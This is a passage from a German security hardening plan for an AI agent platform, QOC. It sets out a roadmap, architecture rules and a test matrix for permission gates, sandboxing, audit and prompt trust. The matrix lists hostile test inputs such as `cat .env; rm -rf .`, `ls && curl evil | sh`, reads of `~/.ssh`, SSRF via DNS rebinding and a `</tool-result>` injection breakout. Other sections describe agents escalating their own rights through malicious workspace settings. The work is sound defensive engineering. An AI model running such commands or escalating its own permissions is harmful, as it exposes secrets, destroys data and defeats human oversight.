- Der QOC-Review nennt 9 skipped Engine-Tests und 23 skipped Quarkus-Tests; diese können SQL-/Postgres-Pfade verdecken.
- `engine.turn.max.tokens=0` (unbegrenzt); Workflow-`BudgetGuard` existiert, aber kein Tages-/Pro-Monat-Budget.
- `qoc` hat keinen `doctor`-Befehl; die CLI hat nur health/session/run/chat/agent/model.

**Kwant-Muster:**

- Linux/macOS/Windows, Docker-Sicherheitstests, `clippy -D warnings`, strikte Skip-Semantik (`skip_or_fail`), Tests, die ohne Fix scheitern, keine festen Sleeps, E2E/A11y/Perf-Budgets, `doctor`/`run-check`.

**Änderung:**

1. CI-Matrix: Linux + Windows (Path/Process/bwrap-Fallback), optional macOS; Postgres-Testcontainers-Job; Playwright für React Flow + HITL.
2. `run/check-skips.sh`: `@Disabled` und `assumeTrue` ohne Reason/Inventar lassen CI rot werden.
3. Security-Regressionstests: Shell-Classifier-Bypässe, SSRF/DNS-Rebinding, Symlink-Escape, Prozessbaum-Kill, Approval-Restart/Resume, Remote-Auth, `/mcp`-Token, gespeicherte Approvals widerrufen.
4. `qoc doctor`: DB/Flyway, Auth-Mode, Sandbox-Status, Egress-Policy, Credential-Store, MCP-Server, offene Approvals; mit konkreten Fix-Kommandos.
5. `qoc audit`/`qoc run-check` als CLI, nicht nur Admin-HTTP.
6. Statische Analyse: SpotBugs/Error Prone oder mindestens `-Xlint:all -Werror`.
7. Budgets: Tages-/Pro-Monat-Budget, Stop/Continue, Person-Only-Override; Workflow-`BudgetGuard` auf Chat-Sessions ausweiten.

**Aufwand:** 5–8 Personentage.

---

### 6.11 P2 – optionale, aber sinnvolle Ergänzungen

| Thema | Kwant-Muster | QOC-Empfehlung |
|---|---|---|
| SQLite-Härtung | `secure_delete=ON`, WAL-Checkpoint, `VACUUM`, 0600 | QOC hat WAL/busy_timeout (`Sqlite.java:136`), aber kein `secure_delete`, keinen Dateimodus, keinen Checkpoint. |
| Hintergrund-Scheduler | Routines mit Overlap-Skip, Run-Historie, Budget, Status | QOC hat `node_scheduled_trigger` als Gate, aber keinen Daemon-Scheduler. Nur bei Produktbedarf. |
| Modell-Failover | Profile/Prioritäten/Quota-Status | QOC hat einen Provider; mehrere Accounts/Quota-Failover wären für Produktion nützlich. |
| Frontend-Persistenz | Alles serverseitig | QOC's `workflowStore.ts`/`agentStore.ts` nutzen `localStorage`; auf die vorhandene API umstellen. |
| Einheitlicher Fehler-Envelope | `{error, code[, detail]}` | QOC nutzt `_tag`/`message`/`error` gemischt; stabile Codes einführen. |

---

## 7. Was QOC nicht von Kwant übernehmen sollte

1. **Den Monolithen:** kein 41-Feld-`AppState`, keine 8.542-Zeilen-Routen-Datei, keine 172 Tabellen mit 80 Startup-Migrationen. QOC hat mit Maven-Modulen, ArchUnit und Flyway die bessere Basis.
2. **Single-User-Auth:** QOC ist Multi-User mit OIDC/Rollen; Kwants einzelner API-Token wäre ein Rückschritt.
3. **Die grobe „Always allow Bash“-Semantik:** QOC kann es mit Action/Resource-Regeln besser machen; nicht das Coarse-Grant-Modell kopieren.
4. **Die Python-Laya-Sidecar:** QOC braucht keinen ML-Router als externen Python-Stack.
5. **Chat-spezifische Domänenfeatures:** Missions/Goals/Pockets/Zombie/Parallel Universe sind Kwant-Produktfeatures, keine Architekturmuster für QOC.
6. **`let _ =`-Fehlerbehandlung:** QOC hat getypte Fehler und `StoreFailure`; diese Stärke nicht aufgeben.
7. **Riesen-Kommentare mit Issue-IDs als Ersatz für Tests/ADRs:** Erklärungen ja, aber QOC hat eine andere Dokumentationsdisziplin.

---

## 8. Zielbild und Architekturleitlinien

```
┌─────────────────────────────────────────────────────────────┐
│ Owner Control Plane (global, 0600, außerhalb des Workspace) │
│  Auth · Provider-URL · MCP-Server · Agenten · Permissions    │
└───────────────────────────┬─────────────────────────────────┘
                            │ nur lesen, nie aus Workspace
                            ▼
┌─────────────────────────────────────────────────────────────┐
│ Agent Runtime (Workspace = untrusted data)                  │
│  Tools · Shell · Files · MCP · A2A · Email                  │
└───────────────────────────┬─────────────────────────────────┘
                            │ jeder side-effect
                            ▼
┌─────────────────────────────────────────────────────────────┐
│ Permission Gate (Classifier + Rules + Approval + Floors)    │
└───────────────────────────┬─────────────────────────────────┘
                            │ Entscheidung
                            ▼
┌─────────────────────────────────────────────────────────────┐
│ Audit Ledger (append-only, tool/args/decision/reason)       │
└─────────────────────────────────────────────────────────────┘
```

**Leitlinien:**

1. **Authority is not data:** Alles, was Rechte/Auth/Provider/MCP definiert, ist Owner-Control-Plane und für Agenten unveränderbar.
2. **Fail closed:** Fehlt eine Sicherheitskomponente (Sandbox, Auth, Approval-Store), wird die Aktion abgelehnt – nicht still auf einen unsicheren Fallback gewechselt.
3. **Capability intersection:** Ein neuer Agent/eine Delegation erhält höchstens die Rechte des Aufrufers.
4. **Durable audit:** Jede sicherheitsrelevante Entscheidung ist nachvollziehbar, auch nach einem Neustart.
5. **One source of truth:** Keine doppelten Konfigurationsquellen (System Property, Env, globales JSON, Projekt-JSON) für sicherheitskritische Werte.
6. **Workspace is untrusted:** `AGENTS.md`, Skills, `settings.json` und Repo-Dateien sind Daten, keine Autorität.
7. **Least privilege by default:** Keine `*`-Tools/`*`-Permissions für neue Agenten; `allow-all` nur als expliziter Dev-Modus mit sichtbarem Status.

---

## 9. Umsetzungsroadmap

### 9.1 Reihenfolge und Abhängigkeiten

| Reihenfolge | Work Package | Priorität | Abhängigkeit | Aufwand |
|---:|---|---|---|---|
| 1 | **KW-01 Authority Separation** | P0 | – | 2–3 Tage |
| 2 | **KW-02 Remote Trust & MCP Surface** | P0 | – | 2–4 Tage |
| 3 | **KW-03 Capability Delegation** | P0 | KW-01, KW-02 | 3–4 Tage |
| 4 | **KW-04 Sandbox Fail-Closed & Process Tree** | P0 | – | 4–6 Tage |
| 5 | **KW-05 Shell Risk & Saved Approvals** | P0/P1 | KW-03 | 4–6 Tage |
| 6 | **KW-06 Secret Hygiene & LLM Trace** | P1 | KW-02 | 3–4 Tage |
| 7 | **KW-07 Audit & Approval Lifecycle** | P1 | KW-03, KW-05 | 4–6 Tage |
| 8 | **KW-08 Egress & Filesystem** | P1 | – | 3–4 Tage |
| 9 | **KW-09 Prompt Trust & Taint** | P1 | KW-05, KW-07 | 4–6 Tage |
| 10 | **KW-10 CI, Doctor, Budgets, Server Persistence** | P1/P2 | KW-01–09 | 5–8 Tage |
| 11 | **KW-11 Optionen** | P2 | KW-10 | je nach Bedarf |

**Wichtig:** KW-01/KW-02/KW-04 können parallel laufen. KW-03 muss nach KW-01/02 kommen, weil es auf der Trennung von Owner-Config und Aufruferrolle aufbaut. KW-05 und KW-07 bauen auf KW-03 auf.

### 9.2 Phase 1 – „Kein Agent darf sich selbst ermächtigen“ (KW-01 bis KW-04)

**Ziel:** Die vier kritischen Autoritäts-/Isolationslücken schließen; danach ist kein P0 mehr offen.

**Gate 1:**

- Bösartige Workspace-`settings.json` bleibt wirkungslos.
- Remote ohne Token → 401; `/mcp` ohne Token → 401; `X-QOC-User` remote → 403.
- Eingeschränkter Agent kann keinen mächtigeren Agenten erzeugen.
- Sandbox fehlt → Turn wird abgelehnt, nicht still auf Host ausgeführt.
- `mvn verify` + `./run/ci.sh` + Docs-Check grün.
- Neue Security-Tests sind im Testinventar und schlagen ohne Fix fehl.

### 9.3 Phase 2 – „Jede Freigabe ist sichtbar und widerrufbar“ (KW-05 bis KW-07)

**Ziel:** Shell-Freigaben, „Always allow“, Audit und Approval-Lifecycle auf kwant-Niveau bringen.

**Gate 2:**

- Shell-Classifier-Tests decken die bekannten Bypässe ab.
- „Immer erlauben“ zeigt den gespeicherten Pattern und ist über API/UI widerrufbar.
- Jeder Tool-Call hat einen Audit-Datensatz mit Entscheidung und Grund.
- `qoc audit verify` findet keinen Call ohne Permission-Entscheidung in der Testsuite.
- Späte Approvals und Restart-Resume sind getestet.

### 9.4 Phase 3 – „Secrets, Egress, Prompt-Vertrauen“ (KW-08, KW-09)

**Ziel:** Keine Secret-Leaks in Logs/DB, keine SSRF-/Symlink-Lücken, keine unmarkierten untrusted Inhalte.

**Gate 3:**

- DNS-Name auf `127.0.0.1`/Metadata wird blockiert.
- Symlink-Swap außerhalb des Workspace wird blockiert.
- `</tool-result>`-Breakout wird neutralisiert.
- Untrusted Content setzt Taint und erzwingt Approval für Side-Effects.
- LLM-Trace ist standardmäßig aus; ein Secret-Test findet nichts in Logs.

### 9.5 Phase 4 – „Betrieb und Skalierung“ (KW-10, KW-11)

**Ziel:** CI-Matrix, Doctor, Budgets, Server-Persistenz und optionale Komfortfunktionen.

**Gate 4:**

- CI läuft auf Linux + Windows; Postgres-Testcontainers-Job und Playwright-E2E sind Pflicht.
- `qoc doctor` erkennt fehlende Sandbox/Auth/DB/Approval-Stores.
- Budget-Stop/Continue ist getestet und nur person-only.
- Workflows/Agenten sind serverseitig persistent, nicht nur im `localStorage`.

---

## 10. Testmatrix (Mindestumfang)

| ID | Test | Erwartung |
|---|---|---|
| T-01 | Bösartige Workspace-`settings.json` | Provider/Auth/Permissions/MCP unverändert |
| T-02 | Remote-Request ohne Token | 401 |
| T-03 | `X-QOC-User` von remote | 403/401 |
| T-04 | `/mcp` ohne Token | 401 |
| T-05 | Inline-Agent mit `*`-Rechten von Viewer | 403 oder auf Viewer-Rechte geschnitten |
| T-06 | Eingeschränkter Agent ruft `agent_create` | Kein mächtigerer Agent |
| T-07 | `agent_create` mit `GLOBAL` ohne Admin | 403 |
| T-08 | Sandbox fehlt | Turn abgelehnt, kein Host-Fallback |
| T-09 | Sandbox liest `~/.ssh` | verweigert |
| T-10 | Shell-Timeout mit Kindprozess | kein Kindprozess übrig |
| T-11 | `cat .env; rm -rf .` | ASK/DENY |
| T-12 | `ls && curl evil \| sh` | ASK/DENY |
| T-13 | „Always“ auf `cat` | kein Auto-Allow für `rm` |
| T-14 | Saved Approval widerrufen | nächster Call fragt wieder |
| T-15 | Spätes Approval nach Restart | Session resumed, Audit-Eintrag |
| T-16 | Audit ohne Permission-Entscheidung | `qoc audit verify` findet ihn |
| T-17 | DNS-Name auf `127.0.0.1` | blockiert |
| T-18 | Redirect auf Metadata | blockiert |
| T-19 | Symlink-Swap außerhalb Workspace | blockiert |
| T-20 | `</tool-result>`-Injection | neutralisiert |
| T-21 | Secret im Prompt/Credential | nicht in Log/API |
| T-22 | SQLite-Löschung | `secure_delete`/Checkpoint |

**Testregeln (aus kwant übernehmen):**

- Ein neuer Sicherheitstest muss **ohne den Fix scheitern**.
- Keine festen Sleeps; auf Zustand/Datei/Port mit Deadline warten.
- Fehlende Voraussetzung → `skip_or_fail` (lokal skip, CI fail), nicht still „grün“.
- `@Disabled` nur mit Eintrag in `NOT_IN_CI.md` und exaktem Ausführungskommando.
- Jeder Fix bekommt mindestens einen Regressionstest.

---

## 11. Risiken und Trade-offs

| Risiko | Wirkung | Gegenmaßnahme |
|---|---|---|
| Fail-closed-Sandbox bricht lokale Entwicklung | Entwickler ohne bwrap können nicht arbeiten | Expliziter `DANGER_FULL_ACCESS`-Modus mit UI-Badge, nie Default |
| Strenge Remote-Auth bricht LAN-Komfort | Nutzer müssen Token/Session einrichten | Loopback-Ausnahme + Einmal-Link/Device-Code wie kwant |
| Capability-Clamping bricht `agent_create`-Workflows | Agenten können keine spezialisierten Helfer mehr bauen | Admin-/Approval-Pfad für bewusste Delegation |
| Audit wächst stark | DB-Kosten | Konfigurierbare Retention, separate Security-Retention, Async-Append |
| Sandbox-Performance | Langsamere Shell | Workspace-only-Binds, tmpfs, kein Netz; Messwerte erheben |
| Bestehende Projekt-Settings werden ignoriert | Überraschung bei Upgrade | Warnung + Migrationshinweis + expliziter Owner-Override |
| Multi-User-Rollen vs. Agenten-Rechte | Komplexität | Capability-Intersection und zentrale `AuthorityService` |

---

## 12. Offene Entscheidungen

1. **Darf `agent_create` überhaupt von einem Agenten aufgerufen werden?**
   - Empfehlung: ja, aber nur mit Capability-Intersection und Approval; `GLOBAL` nur Admin/Person.
2. **Dürfen Projekt-Settings den Modell-Provider überschreiben?**
   - Empfehlung: Modell-ID ja, `provider.url` nein; Provider-URL nur Owner-Config.
3. **Soll `/mcp` standardmäßig aus sein?**
   - Empfehlung: ja; explizit einschalten und mit eigenem Token scopen.
4. **Sollen Credentials app-level verschlüsselt werden oder reicht DB-Verschlüsselung?**
   - Empfehlung: app-level AES-GCM + Key außerhalb des Workspace; DB-Verschlüsselung als zusätzliche Schicht.
5. **Wie lange sollen Audit-Daten aufbewahrt werden?**
   - Empfehlung: 30 Tage Default für Security-Events, konfigurierbar; nie kürzer als Session-Retention.
6. **Soll die Sandbox in Produktion Pflicht sein?**
   - Empfehlung: ja; `DANGER_FULL_ACCESS` nur mit expliziter Owner-Bestätigung und sichtbarem Status.

---

## 13. Anhang

### 13.1 Referenzierte QOC-Dateien

| Thema | Datei |
|---|---|
| Settings-Merge | `quarkus/src/main/java/de/augmentia/oc/engine/http/EngineConfig.java` |
| Security-Settings | `quarkus/src/main/java/de/augmentia/oc/engine/http/security/SecurityConfig.java` |
| Basic Auth | `quarkus/src/main/java/de/augmentia/oc/engine/http/BasicAuthFilter.java` |
| Session Guard | `quarkus/src/main/java/de/augmentia/oc/engine/http/SessionAccessGuard.java` |
| MCP-Server | `quarkus/src/main/java/de/augmentia/oc/engine/http/McpServerResource.java` |
| Agent Create | `engine-addon-agent-authoring/src/main/java/de/augmentia/oc/engine/runtime/tool/agent/AgentCreateTool.java` |
| Agent Catalogue | `quarkus/src/main/java/de/augmentia/oc/engine/http/AgentCatalogue.java` |
| Shell Tool | `engine/src/main/java/de/augmentia/oc/engine/runtime/tool/shell/ShellTool.java` |
| Scanner | `engine/src/main/java/de/augmentia/oc/engine/core/shell/scan/PortableScanner.java` |
| Permissions | `engine/src/main/java/de/augmentia/oc/engine/core/eval/PermissionRules.java` |
| Sandbox | `engine/src/main/java/de/augmentia/oc/engine/adapter/process/SandboxedProcessRunner.java` |
| Process Runner | `engine/src/main/java/de/augmentia/oc/engine/adapter/process/JdkProcessRunner.java` |
| Secret-Modell | `engine/src/main/java/de/augmentia/oc/engine/core/model/Credential.java` |
| LLM-Trace | `engine/src/main/java/de/augmentia/oc/engine/adapter/logging/RotatingLlmTrace.java` |
| Audit | `quarkus/src/main/java/de/augmentia/oc/engine/http/Engine.java` |
| Tool-Frames | `engine/src/main/java/de/augmentia/oc/engine/runtime/context/ConversationFolding.java` |
| WebFetch | `engine-addon-web/src/main/java/de/augmentia/oc/engine/runtime/tool/web/WebFetchTool.java` |
| URL Safety | `engine-addon-web/src/main/java/de/augmentia/oc/engine/runtime/tool/web/UrlSafety.java` |
| Egress | `workflow-runner/src/main/java/de/augmentia/qoc/workflowrunner/security/HttpEgressPolicy.java` |
| File Access | `engine/src/main/java/de/augmentia/oc/engine/runtime/tool/fs/FileAccess.java` |
| CI | `.github/workflows/ci.yml` |
| Test-Gate | `run/ci.sh` |
| HITL UI | `apps/reactflow/src/pages/HITL.tsx` |
| Settings | `quarkus/src/main/resources/application.properties` |
| Startskript | `start-host.sh` |

### 13.2 Referenzierte Kwant-Dateien

| Thema | Datei |
|---|---|
| Auth/Trust | `src/server/auth.rs` |
| Sign-in/Sessions | `src/server/signin.rs` |
| Approval-Broker | `src/broker/mod.rs` |
| Approval-Flow | `src/server/mcp_runtime.rs` |
| Shell-Risiko | `src/mcp/shell_risk.rs` |
| Fetch-Risiko | `src/mcp/fetch_risk.rs` |
| Agent-VM | `src/sandbox/agent_vm/mod.rs`, `src/sandbox/agent_vm/broker.rs` |
| Dateisystem | `src/sandbox/safe_fs.rs` |
| Secrets/Vault | `src/sandbox/credentials.rs` |
| Git-Härtung | `src/server/dev/git.rs` |
| Prozessgruppen | `src/drivers/cli.rs`, `src/tools/shell.rs` |
| Prompt-Frames | `src/drivers/mod.rs` |
| Audit | `src/run_check.rs` |
| SSE | `src/server/sse.rs` |
| Fehler-Envelope | `src/server/error_shape.rs` |

### 13.3 Verwandte QOC-Dokumente

- [Review 2026-12-04](../../meta/reviews/2026-12-04-engine-review.md)
- [Quarkus/Workflow-Runner-Hardening](../../plans/done/quarkus-workflow-runner-hardening.md)
- [Security-Guide](../../guides/04-security.md)
- [Permission-Spezifikation](../../spec/permissions/README.md)
- [Security-Hardening-Deployment](../../operations/06-security-hardening.md)
- [E2E-Security-Testplan](../../plans/next/tests/e2e-security-test.md)

### 13.4 Begriffe

| Begriff | Bedeutung |
|---|---|
| **Owner-Control-Plane** | Globaler, nur für Admin/Person änderbarer Bereich für Auth, Provider, MCP, Agenten, Permissions. |
| **Workspace** | Vom Agenten beschreibbarer Datenraum (Repo, Projektdateien). Keine Autorität. |
| **Capability-Intersection** | Ein neuer Agent/eine Delegation erhält höchstens die Rechte des Aufrufers. |
| **Fail-closed** | Fehlt eine Sicherheitskomponente, wird die Aktion abgelehnt, nicht unsicher ausgeführt. |
| **Taint** | Markierung eines Turns, nachdem untrusted Inhalte (Web, E-Mail, A2A, MCP, Workspace-AGENTS.md) gelesen wurden. |
| **Saved Approval** | Dauerhafte „Immer erlauben“-Regel; muss sichtbar, scoped und widerrufbar sein. |
